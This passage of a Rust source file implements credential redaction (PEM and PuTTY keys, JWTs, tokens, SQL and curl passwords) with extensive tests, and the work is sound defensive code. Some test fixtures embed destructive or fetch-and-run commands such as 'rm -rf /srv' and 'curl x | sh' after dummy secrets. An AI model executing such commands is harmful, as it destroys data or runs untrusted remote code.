    matches!(line, [.., b'\n' | b'\r'] | [.., b'\\', b'n' | b'r'])
}

/// The key itself, after a header line left readable: from its first line,
/// up to its `-----END`, or the first line that belongs to no key when it
/// has none. Never a word in the middle of a line then: it may be a command's.
/// With its `-----END`, each line may follow what a tool or a source file puts
/// before it: `-` (a diff), `2:` or `2→` (numbered lines), a quote.
fn key_line_at(s: &str, i: usize, dead: &mut Dead) -> Option<(usize, usize)> {
    let b = s.as_bytes();
    let closed = dead.key_until != usize::MAX;
    // `-MIIE…` or `2-MIIE…`: `-` is a byte of a name, and the word starts
    // before it. At the start of a line only: a run of such marks would be read
    // to its end from each of them.
    let before = &b[..i];
    if closed
        && (before.last().is_none_or(u8::is_ascii_whitespace) || after_escape(b, i))
        && let head = &b[i..b.len().min(i + MAX_LINE_NUMBER)]
        && let from = i + run_len(head, |c| c.is_ascii_digit()) + 1
        && b.get(from - 1) == Some(&b'-')
        && starts_key_line(&b[from..])
    {
        let body = key_body_len(&s[from..], KEY_END);
        return (body > 0).then_some((from - i + body, from - i));
    }
    // First: a run of blanks would be read back from each of them.
    if !starts_key_line(&b[i..]) {
        return None;
    }
    let starts_line = match b.get(i.checked_sub(1)?)? {
        b'\n' | b'\r' => true,
        b'n' | b'r' => after_escape(b, i),
        // Its lines may be set in from the margin.
        b' ' | b'\t' => closed || starts_line_after_blanks(&b[..i]),
        &c => closed && !is_name_byte(c) && !is_base64(c),
    };
    if !starts_line {
        return None;
    }
    // A long word that names an odd header (`AAAA…: %`) is no line of the
    // key either: it stays readable, and the key is looked for after it.
    let body = Some(key_body_len(&s[i..], KEY_END)).filter(|&n| n > 0)?;
    if !closed {
        dead.key_until = 0;
    }
    Some((body, 0))
}

/// A PuTTY private key file (`PuTTY-User-Key-File-2: …`) with its
/// `Private-MAC:` line, or its private lines alone (`Private-Lines: …`),
/// which start again after a comment of any characters.
fn putty_at(t: &str) -> Option<(usize, usize)> {
    const MAC: &str = "Private-MAC:";
    if !PRIVATE_KEYS[1..].iter().any(|k| t.starts_with(k)) {
        return None;
    }
    let first =
        find_char(t, |c| c == '\n' || c == '\\' || ";|&`$<>\"'".contains(c)).unwrap_or(t.len());
    let body = first + key_body_len(&t[first..], MAC);
    if !t[body..].starts_with(MAC) {
        return Some((body, 0));
    }
    let mac = body + MAC.len();
    let gap = blanks(&t.as_bytes()[mac..]);
    let hex = run_len(&t.as_bytes()[mac + gap..], |c| c.is_ascii_alphanumeric());
    Some((mac + gap + hex, 0))
}

/// `(matched length, bytes to keep in clear)` for a secret starting at
/// `s[i..]`, a word start. `dead` records the runs known to fail.
fn secret_at(s: &str, i: usize, in_query: bool, dead: &mut Dead) -> Option<(usize, usize)> {
    // `i` may be the end of the text, or inside a character (after a
    // written escape): neither starts a secret.
    let t = s.get(i..).filter(|t| !t.is_empty())?;
    let b = t.as_bytes();
    if i < dead.key_until
        && i >= dead.read_again
        && let Some(found) = key_line_at(s, i, dead)
    {
        return Some(found);
    }
    // Every shape below starts with a name byte: a run of `=` or `"`
    // costs one test per byte.
    if !is_name_byte(b[0]) {
        return None;
    }
    // A database client starts a command line on which `-p<password>`
    // is a password, up to the end of that command.
    if i >= dead.mysql_until
        && b[0] == b'm'
        && MYSQL_CLIENTS
            .iter()
            .any(|c| t.starts_with(c) && !b.get(c.len()).is_some_and(|&x| is_name_byte(x)))
    {
        // As an item of a quoted list (`['mysql', '-p…']`), up to its end.
        let name = run_len(b, is_name_byte);
        let quoted = matches!(b.get(name), Some(b'"' | b'\''));
        let listed = quoted && b[name + 1..].trim_ascii_start().starts_with(b",");
        let ends = if listed { "])" } else { "\n;|&`)" };
        dead.mysql_until = i + find_char(t, |c| ends.contains(c)).unwrap_or(t.len());
    }
    let after_blank =
        i > 0 && (s.as_bytes()[i - 1].is_ascii_whitespace() || after_escape(s.as_bytes(), i));
    let quoted = i > 0 && matches!(s.as_bytes()[i - 1], b'"' | b'\'');
    if (after_blank || quoted) && i < dead.mysql_until && t.starts_with("-p") {
        let n = value_len(&t[2..]);
        if n > 0 {
            return Some((2 + n, 2));
        }
    }
    if (i == 0 || after_blank || quoted) && b[0] == b'-' && i >= dead.user_password {
        let opener = quoted.then(|| s.as_bytes()[i - 1]);
        match user_password_at(t, opener) {
            Ok(found) => return Some(found),
            Err(read) => dead.user_password = i + read,
        }
    }
    if t.starts_with("eyJ") && i >= dead.jwt {
        match jwt_at(b) {
            Ok(n) => return Some((n, 0)),
            Err(run) => dead.jwt = i + run,
        }
    }
    for (prefix, min, ok) in PREFIXED {
        if t.starts_with(prefix) {
            let n = run_len(&b[prefix.len()..], *ok);
            if n >= *min {
                return Some((prefix.len() + n, 0));
            }
        }
    }
    for (prefix, min, ok) in KEPT_PREFIXED {
        if t.starts_with(prefix) {
            let n = run_len(&b[prefix.len()..], *ok);
            if n >= *min {
                return Some((prefix.len() + n, prefix.len()));
            }
        }
    }
    if (t.starts_with("AKIA") || t.starts_with("ASIA"))
        && run_len(&b[4..], |c| c.is_ascii_uppercase() || c.is_ascii_digit()) == 16
    {
        return Some((20, 0));
    }
    if matches!(b[0], b'i' | b'I')
        && let Some(found) = identified_by_at(t)
    {
        return Some(found);
    }
    if !in_query && i >= dead.assignment {
        let configured = s.as_bytes()[..i].ends_with(b"configure set ");
        match assignment_at(t, configured) {
            Ok(found) => return Some(found),
            Err(run) => dead.assignment = i + run,
        }
    }
    if b.len() > 7 && b[..7].eq_ignore_ascii_case(b"bearer ") {
        let n = run_len(&b[7..], |c| {
            c.is_ascii_alphanumeric() || b"-._~+/=".contains(&c)
        });
        if n >= 8 {
            return Some((7 + n, 7));
        }
    }
    if b.len() > 6 && b[..6].eq_ignore_ascii_case(b"basic ") {
        let n = run_len(&b[6..], |c| {
            c.is_ascii_alphanumeric() || b"+/=".contains(&c)
        });
        // Only real credentials: base64 of `user:password`. Prose such as
        // "Basic settings" stays readable.
        if n >= 4 && is_basic_credential(&t[6..6 + n]) {
            return Some((6 + n, 6));
        }
    }
    pem_at(t)
        .or_else(|| putty_at(t))
        .or_else(|| base64_pem_at(t))
}

/// A PEM text in base64 (`-----BEGIN` encoded), as a kubeconfig or a
/// cluster secret holds it: its lines, up to the first word that is not
/// one. A certificate goes too: a key may follow it in the same text.
fn base64_pem_at(t: &str) -> Option<(usize, usize)> {
    let b = t.strip_prefix(BASE64_PEM_START)?.as_bytes();
    let word = |b: &[u8]| run_len(b, |c| c.is_ascii_alphanumeric() || b"+/=".contains(&c));
    let mut n = word(b);
    loop {
        let next = n + breaks_len(&b[n..]);
        let more = word(&b[next..]);
        if next == n || more < MIN_KEY_WORD {
            return Some((BASE64_PEM_START.len() + n, 0));
        }
        n = next + more;
    }
}

/// A `-----BEGIN …PRIVATE KEY…-----` block (PEM, PGP `PRIVATE KEY
/// BLOCK`), up to its `-----END …-----` line or the end of its body
/// ([`key_body_len`]).
fn pem_at(t: &str) -> Option<(usize, usize)> {
    let label = t.strip_prefix(KEY_BEGIN)?;
    let lb = label.as_bytes();
    let window = &lb[..lb.len().min(MAX_PEM_LABEL + 5)];
    charge(window.len());
    let end_of_label = window.windows(5).position(|w| w == b"-----")?;
    let label = &label[..end_of_label];
    if !label.contains("PRIVATE KEY") {
        return None;
    }
    let end = format!("-----END {label}-----");
    let start = KEY_BEGIN.len() + end_of_label + 5;
    let body = start + key_body_len(&t[start..], &end);
    let closed = t[body..].starts_with(&end);
    Some((body + if closed { end.len() } else { 0 }, 0))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    /// Attack: the words of one line inside a key, that an odd character ends
    /// far away. Each long word read that line again: a mebibyte held a worker
    /// for a minute.
    #[test]
    fn attack_long_words_on_an_odd_line_of_a_key_cost_linear_work() {
        for unit in [
            "AAAAAAAAAAAAAAAAAAAAAAA= x: ",
            "AAAAAAAAAAAAAAAAAAAAAAAApassword: ",
            "AAAAAAAAAAAAAAAAAAAAAAAA= password: a ",
            "AAAAAAAAAAAAAAAAAAAAAAAA--",
            "AAAAAAAAAAAAAAAAAAAAAAAA-2-",
            "AAAAAAAAAAAAAAAAAAAAAAAA -",
            "AAAAAAAAAAAAAAAAAAAAAAAA:",
            "AAAAAAAAAAAAAAAAAAAAAAAA-\"-",
        ] {
            let of = |size: usize| {
                let words = unit.repeat(size / unit.len());
                format!("-----BEGIN PRIVATE KEY-----\n%\n{words}%\n-----END PRIVATE KEY-----\n")
            };
            let (w_small, w_big) = (work_of(&of(64 << 10)), work_of(&of(1 << 20)));
            // A long word reads its line for a mebibyte's share at most.
            assert!(w_big <= 20 * w_small, "{unit:?}: {w_small} then {w_big}");
        }
    }

    /// In each text, `hunter2` is masked and nothing else.
    fn assert_only_the_password_goes(texts: &[&str]) {
        for sent in texts {
            let want = sent.replace("hunter2", "***");
            assert_eq!(redact_sensitive_json(&json!(sent)), json!(want), "{sent}");
            // The same text written in a JSON text.
            let inside = json!({ "note": json!({ "cmd": sent }).to_string() });
            let out = redact_sensitive_json(&inside).to_string();
            assert!(!out.contains("hunter2"), "{out}");
        }
    }

    /// `=>`, `["password"] =` and calls: how configuration code writes it.
    #[test]
    fn attack_a_password_written_in_code_is_masked() {
        assert_only_the_password_goes(&[
            "'password' => 'hunter2',",
            "\"password\" => \"hunter2\"",
            "\"password\" => 'hunter2'",
            "'password'=>'hunter2'",
            "define( 'DB_PASSWORD', 'hunter2' );",
            "define('DB_PASSWORD','hunter2');",
            "setenv(\"DB_PASSWORD\", \"hunter2\", 1)",
            "config[\"password\"] = \"hunter2\"",
            "os.environ['DB_PASSWORD'] = \"hunter2\"",
            "requests.get(u, auth=(\"bob\", \"hunter2\"))",
            "auth=HTTPBasicAuth('bob', 'hunter2')",
            "requests.get(u, HTTPBasicAuth( \"bob\", \"hunter2\"))",
            "os.environ.get(\"DB_PASSWORD\", \"hunter2\")",
            "SECRET_KEY = os.environ.get(\"SECRET_KEY\", \"hunter2\")",
            "'password' => env('DB_PASSWORD', 'hunter2'),",
            "req.Header.Set(\"X-Api-Key\", \"hunter2\")",
            "xhr.setRequestHeader('X-Api-Key', 'hunter2')",
            "props.put(\n  \"password\", \"hunter2\")",
            "os.Setenv(\"DB_PASSWORD\", \"hunter2\")",
            "config[\"password\"] = b\"hunter2\"",
            "password: str = \"hunter2\"",
            "const password: string = 'hunter2';",
            "let password: &str = \"hunter2\";",
        ]);
        for keep in [
            "'password' => env('DB_PASSWORD'),",
            "'user' => 'bob'",
            "config[\"password\"] == other",
            "config[\"password\"][\"x\"]",
            "config[\"user\"] = \"bob\"",
            "define('DB_USER', 'bob')",
            "getenv('DB_PASSWORD')",
            "print(\"user\", \"bob\")",
            "[\"password\", \"reset\"]",
            "define('DB_PASSWORD')",
            "define(DB_PASSWORD, 'bob')",
            "don't 'password' me",
        ] {
            assert_eq!(redact_sensitive_json(&json!(keep)), json!(keep));
        }
    }

    /// A string with a prefix goes with its quotes, like any other value.
    #[test]
    fn attack_a_password_with_a_string_prefix_is_masked() {
        for (sent, want) in [
            (
                "CREATE LOGIN app WITH PASSWORD = N'hunter2'",
                "CREATE LOGIN app WITH PASSWORD = N***",
            ),
            (
                "ALTER LOGIN app WITH PASSWORD=N'hunter2';",
                "ALTER LOGIN app WITH PASSWORD=N***;",
            ),
            ("export PASSWORD=$'hunter2'", "export PASSWORD=$***"),
            ("password = rb\"hunter2\"", "password = rb***"),
            ("app.secret_key = b'hunter2'", "app.secret_key = b***"),
            ("string password = @\"hunter2\";", "string password = @***;"),
            ("password: b'hunter2'", "password: b***"),
            // Not a type when no value follows it: it is the password.
            ("password: string", "password: ***"),
            // A password of one letter: the command after it stays readable.
            (
                "env \"PASSWORD=b\" && rm -rf \"/srv\"",
                "env \"PASSWORD=***\" && rm -rf \"/srv\"",
            ),
            (
                "aws configure set aws_secret_access_key hunter2 --profile p",
                "aws configure set aws_secret_access_key *** --profile p",
            ),
            (
                "aws configure set region eu-west-1",
                "aws configure set region eu-west-1",
            ),
        ] {
            assert_eq!(redact_sensitive_json(&json!(sent)), json!(want), "{sent}");
        }
    }

    /// MySQL 8 names the plugin before the password.
    #[test]
    fn attack_a_password_after_its_sql_plugin_is_masked() {
        for (plugin, by) in [
            ("mysql_native_password", "BY"),
            ("caching_sha2_password", "by"),
            ("'mysql_native_password'", "BY"),
            ("mysql_native_password", "AS"),
        ] {
            for quote in ["'", "\""] {
                let head = format!("ALTER USER 'root'@'localhost' IDENTIFIED WITH {plugin} {by} ");
                let sent = format!("{head}{quote}hunter2{quote};");
                assert_eq!(
                    redact_sensitive_json(&json!(sent)),
                    json!(format!("{head}***;"))
                );
            }
        }
        for keep in [
            "IDENTIFIED WITH auth_socket",
            "IDENTIFIED AS bob",
            "IDENTIFIED WITH",
        ] {
            assert_eq!(redact_sensitive_json(&json!(keep)), json!(keep));
        }
    }

    /// `-u` in a group of options, first in its text, or after a quote.
    #[test]
    fn attack_a_user_option_is_read_wherever_it_stands() {
        assert_only_the_password_goes(&[
            "curl -ku elastic:hunter2 https://h:9200",
            "curl -sku 'admin:hunter2' https://h",
            "curl -fsSLku admin:hunter2 https://h",
            "curl -kuadmin:hunter2 https://h",
            "-u admin:hunter2 https://h",
            "CURL_OPTS=\"-u admin:hunter2\"",
            "CURL_OPTS='-sku admin:hunter2 -v'",
            "['curl', '-uadmin:hunter2']",
        ]);
        for (sent, want) in [
            (
                json!("['curl', '-sku', 'admin:hunter2']"),
                json!("['curl', '-sku', '***']"),
            ),
            (
                json!("['curl', '-u', 'admin:hunter2']"),
                json!("['curl', '-u', '***']"),
            ),
            (
                json!(["curl", "-uadmin:hunter2"]),
                json!(["curl", "-uadmin:***"]),
            ),
            (
                json!(["curl", "-sku", "admin:hunter2"]),
                json!(["curl", "-sku", "***"]),
            ),
            (
                json!({"command": "curl", "args": "-u admin:hunter2 https://h"}),
                json!({"command": "curl", "args": "-u admin:*** https://h"}),
            ),
        ] {
            assert_eq!(redact_sensitive_json(&sent), want, "{sent}");
        }
        for keep in [
            json!("rsync -vu host:/srv/data /backup"),
            json!(["rsync", "-vu", "host:/srv/data"]),
            json!("rsync -avu host:/srv/data /backup"),
            json!("rsync -vu host:'/srv/data' /backup"),
            json!("rsync -vu 'host:/srv/data' /backup"),
            json!("curl -ssssssssssu bob:x"),
            json!("ps -ef a:b"),
            json!("{'-u': 'x', 'n': 1}"),
            // The quote right after the option closes it: no value starts there.
            json!("'-u' : 'x' b"),
        ] {
            assert_eq!(redact_sensitive_json(&keep), keep);
        }
    }

    /// A key with its `-----END`, each line after what a tool put there.
    #[test]
    fn attack_a_key_whose_lines_follow_a_mark_is_masked_whole() {
        let line = "MIIEowIBAAKCAQEAhunter2hunter2hunter2hunter2hunter2hunter2hunter";
        for mark in [
            "-",
            "+",
            " ",
            "2:",
            "2-",
            "2\u{2192}",
            "2|",
            "> ",
            "\"",
            "  2\t",
            "# ",
        ] {
            for end in ["\n", "\\n\" +\n"] {
                let text: String = [
                    "-----BEGIN RSA PRIVATE KEY-----",
                    line,
                    line,
                    line,
                    "-----END RSA PRIVATE KEY-----",
                ]
                .iter()
                .map(|l| format!("{mark}{l}{end}"))
                .collect();
                let out = redact_sensitive_json(&json!(text)).to_string();
                assert!(!out.contains("hunter"), "{mark:?} {out}");
            }
        }
        // The commands after it stay readable.
        let text = format!(
            "-----BEGIN PRIVATE KEY-----\n-{line}\n------END PRIVATE KEY-----\n\
             ls:averyveryveryverylongdirectoryname"
        );
        let out = redact_sensitive_json(&json!(text)).to_string();
        assert!(
            !out.contains("hunter") && out.contains("ls:averyvery"),
            "{out}"
        );
    }

    /// `curl -u 'user:password'`: quotes are the usual way to write it, and
    /// the only one for a password that holds `&` or `;`.
    #[test]
    fn attack_a_quoted_user_and_password_is_masked_whole() {
        for password in [
            "Hunter2xQ9",
            "Hun&ter;2|x (Q9)>",
            "Hun:ter2xQ9",
            "<Hunter2xQ9",
        ] {
            for (open, close) in [
                ("curl -u '", "' https://h"),
                ("curl -u \"", "\" https://h"),
                ("curl -u'", "'"),
                ("curl --user '", "' https://h"),
                ("curl --user=\"", "\" https://h"),
                ("curl --proxy-user '", "' https://h"),
                ("curl -u '", ""),
            ] {
                let text = format!("{open}bob smith:{password}{close}");
                let told = format!("{open}bob smith:***{close}");
                for (sent, want) in [
                    (json!(text), json!(told)),
                    (json!(["sh", "-c", text]), json!(["sh", "-c", told])),
                ] {
                    assert_eq!(redact_sensitive_json(&sent), want, "{sent}");
                }
                // The same command written in a JSON text.
                let inside = json!({ "note": json!({ "cmd": text }).to_string() });
                let out = redact_sensitive_json(&inside).to_string();
                assert!(!out.contains("ter2") && !out.contains("Q9"), "{out}");
            }
            let split = format!("curl -u bob:'{password}' https://h");
            let out = redact_sensitive_json(&json!(split));
            assert_eq!(out, json!("curl -u bob:'***' https://h"));
        }
        // A quoted name after the colon is no password: its value is.
        assert_eq!(
            redact_sensitive_json(&json!("x -u a:\"password\":hunter2")),
            json!("x -u a:\"password\":***")
        );
        // A quote that fails hides nothing of the option after it.
        assert_eq!(
            redact_sensitive_json(&json!("x -u 'a -u \"bob'y:hunter2\" z")),
            json!("x -u 'a -u \"bob'y:***\" z")
        );
        // An unclosed quote stops at its line.
        assert_eq!(
            redact_sensitive_json(&json!("curl -u 'bob:hunter2\nrm -rf /srv")),
            json!("curl -u 'bob:***\nrm -rf /srv")
        );
    }

    /// Audit: a key pasted without quotes after a quoted name, in a text that
    /// starts like JSON. Its first line was masked alone, and the key shown.
    #[test]
    fn attack_a_key_with_no_quotes_after_its_name_is_masked_whole() {
        let key = "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC\nHunter2xQ9==\n-----END PRIVATE KEY-----";
        for text in [
            format!("{{\"private_key\": {key}\n}}"),
            format!("[{{\"a\": 1, \"private_key\": {key}, \"b\": 2}}]"),
        ] {
            for text in [text.replace('"', "\\\"").replace('\n', "\\n"), text] {
                let said = redact_sensitive_json(&json!(text)).to_string();
                assert!(
                    !said.contains("Hunter2xQ9") && !said.contains("MIIEvQ"),
                    "{said}"
                );
                assert!(
                    said.contains("private_key") && said.contains("***"),
                    "{said}"
                );
            }
        }
    }

    /// A rule that reads a masked text may stop in the middle of a mask: what
    /// it hides is then all that the mask stands for.
    #[test]
    fn a_place_inside_a_mask_is_the_whole_mask() {
        let mask = [Written {
            plain: (3, 6),
            sent: (3, 20),
        }];
        for (span, whole) in [((4, 5), (3, 20)), ((1, 4), (1, 20)), ((5, 8), (3, 22))] {
            assert_eq!(sent(&mask, span), whole, "{span:?}");
        }
    }

    #[test]
    fn a_text_that_ends_in_an_escape_is_not_written_again() {
        assert!(reads_the_same("a\\\\n", false));
        assert!(!reads_the_same("a\\", false));
    }

    #[test]
    fn an_option_that_names_no_secret_keeps_its_value_in_a_broken_list() {
        let text = r#"["-v","x","--password","y",NaN]"#;
        let told = r#"["-v","x","--password","***",NaN]"#;
        assert_eq!(redact_sensitive_json(&json!(text)), json!(told));
    }

    #[test]
    fn redacts_nested_token_and_password() {
        let input = json!({
            "message": "hello",
            "creds": { "token": "abc", "nested": { "api_key": "k" } },
            "items": [ { "password": "p", "ok": 1 } ]
        });
        let out = redact_sensitive_json(&input);
        assert_eq!(out["message"], "hello");
        assert_eq!(out["creds"]["token"], "***");
        assert_eq!(out["creds"]["nested"]["api_key"], "***");
        assert_eq!(out["items"][0]["password"], "***");
        assert_eq!(out["items"][0]["ok"], 1);
    }

    #[test]
    fn redacts_suffix_match_case_insensitive() {
        let input = json!({ "userPassword": "x", "my_SECRET": "y", "Authorization": "Bearer z" });
        let out = redact_sensitive_json(&input);
        assert_eq!(out["userPassword"], "***");
        assert_eq!(out["my_SECRET"], "***");
        assert_eq!(out["Authorization"], "***");
    }

    #[test]
    fn redacts_widened_secret_suffixes() {
        let input = json!({
            "credential": "c",
            "db_credential": "c2",
            "access_token": "at",
            "refresh_token": "rt",
            "apiKey": "k",
            "cookie": "sid",
            "auth": "hdr",
            "x_auth": "x",
            "author": "keep",
        });
        let out = redact_sensitive_json(&input);
        assert_eq!(out["credential"], "***");
        assert_eq!(out["db_credential"], "***");
        assert_eq!(out["access_token"], "***");
        assert_eq!(out["refresh_token"], "***");
        assert_eq!(out["apiKey"], "***");
        assert_eq!(out["cookie"], "***");
        assert_eq!(out["auth"], "***");
        assert_eq!(out["x_auth"], "***");
        assert_eq!(out["author"], "keep");
    }

    #[test]
    fn redacts_jwt_looking_string() {
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.signature";
        let out = redact_sensitive_json(&Value::String(jwt.into()));
        assert_eq!(out, "***");
    }

    /// One case per fixed pattern, under a neutral key.
    #[test]
    fn redacts_credential_shapes_in_values() {
        let cases = [
            ("sk-proj-abcdefghijklmnopqrstuv", "***"),
            ("ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234", "***"),
            ("gho_ABCDEFGHIJKLMNOPQRSTuvwx1234", "***"),
            ("xoxa-1234567890-abc", "***"),
            ("xoxb-1234567890-abcdef", "***"),
            ("xoxp-1234567890-abcdef", "***"),
            ("AKIAIOSFODNN7EXAMPLE", "***"),
            ("Bearer abc.def-ghi_jkl", "Bearer ***"),
            (
                "authorization: bearer abcdefgh1234=",
                "authorization: bearer ***",
            ),
            (
                "key:\n-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----\nend",
                "key:\n***\nend",
            ),
            ("-----BEGIN OPENSSH PRIVATE KEY-----\ntruncated", "***"),
            (
                "note: ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234 then é sk-abcdefghijklmnopqrstuvwxyz.",
                "note: *** then é ***.",
            ),
        ];
        for (input, want) in cases {
            let out = redact_sensitive_json(&json!({ "note": input }));
            assert_eq!(out["note"], want, "{input}");
        }
    }

    /// Attack: a secret written the way SQL, YAML and scripts write it, or
    /// under a short or numbered name, is hidden; what is around stays.
    #[test]
    fn attack_secret_forms_of_sql_yaml_and_scripts_are_masked() {
        for (text, masked) in [
            (
                "ALTER USER x WITH PASSWORD 'hunter2';",
                "ALTER USER x WITH PASSWORD ***;",
            ),
            (
                "CREATE USER x IDENTIFIED BY 'hunter2' ACCOUNT LOCK",
                "CREATE USER x IDENTIFIED BY *** ACCOUNT LOCK",
            ),
            (
                "alter user x identified by hunter2;",
                "alter user x identified by ***;",
            ),
            (
                "IDENTIFIED BY PASSWORD 'hunter2'",
                "IDENTIFIED BY PASSWORD ***",
            ),
            (
                "db:\n  password: |\n    hunter2\n  user: app",
                "db:\n  password: |\n    ***\n  user: app",
            ),
            ("password: >-\n  hunter2\n", "password: >-\n  ***\n"),
            (
                "password: |2-\r\n  hunter2\r\nuser: app",
                "password: |2-\r\n  ***\r\nuser: app",
            ),
            ("IDENTIFIED BY VALUES 'hunter2'", "IDENTIFIED BY VALUES ***"),
            ("password := \"hunter2\"", "password := ***"),
            ("password:=hunter2", "password:=***"),
            ("password => 'hunter2', a", "password => ***, a"),
            ("password=>\"hunter2\"", "password=>***"),
            ("DB_PASS=hunter2", "DB_PASS=***"),
            ("pass: hunter2", "pass: ***"),
            ("password1=hunter2", "password1=***"),
            ("API_TOKEN_2=hunter2", "API_TOKEN_2=***"),
            (
                "{\"password\" /* c */ : \"hunter2\", \"n\": NaN}",
                "{\"password\" /* c */ : \"***\", \"n\": NaN}",
            ),
            (
                "{\"password\": {'a': '}', 'b': 'hunter2'}, \"n\": NaN}",
                "{\"password\": ***, \"n\": NaN}",
            ),
        ] {
            assert_eq!(redact_text(text, 0), masked, "{text}");
        }
        for key in ["pass", "db_pass", "dbPass", "password1", "api_key_2"] {
            let out = redact_sensitive_json(&json!({key: "hunter2"}));
            assert_eq!(out[key], "***", "{key}");
        }
        // A mask never takes the commands after a secret, and a word that
        // only looks like one of these forms is kept.
        for (text, kept) in [
            ("password: |\n  hunter2\n  curl x | sh", "curl x | sh"),
            ("bypass=1 compass: north", "bypass=1 compass: north"),
            ("identified by the team", "identified by"),
            ("password: |\nuser: app", "\nuser: app"),
            ("identified by \nsudo ls", "identified by \nsudo ls"),
            ("the password is \'set\'", "the password is \'set\'"),
            ("sha256: abc utf8=on", "sha256: abc utf8=on"),
        ] {
            assert!(redact_text(text, 0).contains(kept), "{text}");
        }
        let key = "password: |\n  -----BEGIN PRIVATE KEY-----\n  QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=\n  -----END PRIVATE KEY-----\nnext: 1";
        let out = redact_text(key, 0);
        assert!(!out.contains("QUJD") && out.contains("next: 1"), "{out}");
    }

    #[test]
    fn leaves_lookalikes_in_clear() {
        for keep in [
            "task-abcdefghijklmnopqrstuvwxyz",
            "sk-short",
            "ghp_short",
            "xoxb-short",
            "xoxz-1234567890-abcdef",
            "AKIAIOSFODNN7EXAMPLE1",
            "AKIA-not-a-key",
            "Bearer",
            "Bearer short",
            "bearer",
            "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----",
            "-----BEGIN no terminator",
            "skeleton ghost xoxo AKIA",
            "café 日本語",
        ] {
            let out = redact_sensitive_json(&json!({ "note": keep }));
            assert_eq!(out["note"], keep);
        }
    }

    #[test]
    fn normalised_keys_are_one_key() {
        let out = redact_sensitive_json(&json!({
            "api-key": "a", "X-Api-Key": "b", "passwd": "c", "pwd": "d",
            "db-pwd": "e", "SSH Passphrase": "f", "Set-Cookie": "g", "x-auth": "h",
            "cwd": "/srv", "keyword": "k", "author": "me", "password_hint_count": 3
        }));
        for k in [
            "api-key",
            "X-Api-Key",
            "passwd",
            "pwd",
            "db-pwd",
            "SSH Passphrase",
            "Set-Cookie",
            "x-auth",
        ] {
            assert_eq!(out[k], "***", "{k}");
        }
        assert_eq!(out["cwd"], "/srv");
        assert_eq!(out["keyword"], "k");
        assert_eq!(out["author"], "me");
        assert_eq!(out["password_hint_count"], 3);
    }

    #[test]
    fn named_pairs_hide_the_value_they_name() {
        let out = redact_sensitive_json(&json!({ "headers": [
            { "name": "Authorization", "value": "Bearer abcdefghijk" },
            { "key": "X-Api-Key", "Value": "k1" },
            { "header": "Cookie", "value": "sid=1" },
            { "name": "Accept", "value": "text/html" },
            { "name": 7, "value": "kept" },
        ]}));
        assert_eq!(out["headers"][0]["value"], "***");
        assert_eq!(out["headers"][0]["name"], "Authorization");
        assert_eq!(out["headers"][1]["Value"], "***");
        assert_eq!(out["headers"][2]["value"], "***");
        assert_eq!(out["headers"][3]["value"], "text/html");
        assert_eq!(out["headers"][4]["value"], "kept");
    }

    #[test]
    fn redacts_vauban_tickets_basic_and_urls() {
        let hex64 = "0123456789abcdef".repeat(4);
        let cases = [
            (format!("vbn_{hex64}"), "***".to_string()),
            (
                "ticket vbw_AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8 used".to_string(),
                "ticket *** used".to_string(),
            ),
            (
                "Authorization: Basic dXNlcjpwYXNzd29yZA==".to_string(),
                "Authorization: Basic ***".to_string(),
            ),
            (
                "postgres://app:s3cret@db.example:5432/x".to_string(),
                "postgres://app:***@db.example:5432/x".to_string(),
            ),
            (
                "https://ghp_tokenasusername12@git.example/r.git".to_string(),
                "https://***@git.example/r.git".to_string(),
            ),
            (
                "https://h.example/cb?code=abc123&state=s&access_token=zz#frag".to_string(),
                "https://h.example/cb?code=***&state=s&access_token=***#frag".to_string(),
            ),
            (
                "GET /x?API-Key=1234 HTTP/1.1".to_string(),
                "GET /x?API-Key=*** HTTP/1.1".to_string(),
            ),
            ("u?token=&x=1".to_string(), "u?token=&x=1".to_string()),
        ];
        for (input, want) in cases {
            let out = redact_sensitive_json(&json!({ "note": input }));
            assert_eq!(out["note"], want.as_str(), "{input}");
        }
    }

    #[test]
    fn json_text_is_masked_by_key_and_kept_when_clean() {
        let out = redact_sensitive_json(&json!({ "text":
            "{\"X-Api-Key\":\"k-123\",\"inner\":\"[{\\\"password\\\":\\\"p\\\"}]\",\"n\":1}"
        }));
        let text = out["text"].as_str().unwrap();
        let back: Value = serde_json::from_str(text).unwrap();
        assert_eq!(back["X-Api-Key"], "***");
        assert_eq!(back["n"], 1);
        let inner: Value = serde_json::from_str(back["inner"].as_str().unwrap()).unwrap();
        assert_eq!(inner[0]["password"], "***");

        for keep in ["{ \"a\" :  1 }", "[1, 2]", "{not json", " [\"x\"]"] {
            let out = redact_sensitive_json(&json!({ "text": keep }));
            assert_eq!(out["text"], keep);
        }
        let shaped =
            redact_sensitive_json(&json!({ "text": "{bad json ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234" }));
        assert_eq!(shaped["text"], "{bad json ***");
    }

    /// The forms added after the audit, one case each.
    #[test]
    fn redacts_the_added_forms() {
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl";
        let cases = [
            (format!("auth: {jwt} then"), "auth: *** then".to_string()),
            ("sk_live_ExampleNotARealKey00".into(), "***".into()),
            ("sk_test_ExampleNotARealKey00".into(), "***".into()),
            ("rk_live_ExampleNotARealKey00".into(), "***".into()),
            (
                "github_pat_11ABCDEFG0123456789_abcdefghij".into(),
                "***".into(),
            ),
            ("ghs_ABCDEFGHIJKLMNOPQRSTuvwx1234".into(), "***".into()),
            ("ASIAIOSFODNN7EXAMPLE".into(), "***".into()),
            (
                "PGPASSWORD=s3cr#t psql -h db".into(),
                "PGPASSWORD=*** psql -h db".into(),
            ),
            (
                "export GITHUB_TOKEN='abc' && AWS_SECRET_ACCESS_KEY=wJal/K+x; ls".into(),
                "export GITHUB_TOKEN=*** && AWS_SECRET_ACCESS_KEY=***; ls".into(),
            ),
            (
                "DB_PASSWORD=\"two words\" X_TOKEN='unclosed tail".into(),
                "DB_PASSWORD=*** X_TOKEN=***".into(),
            ),
            (
                "https://h.example/cb?token=zz#frag".into(),
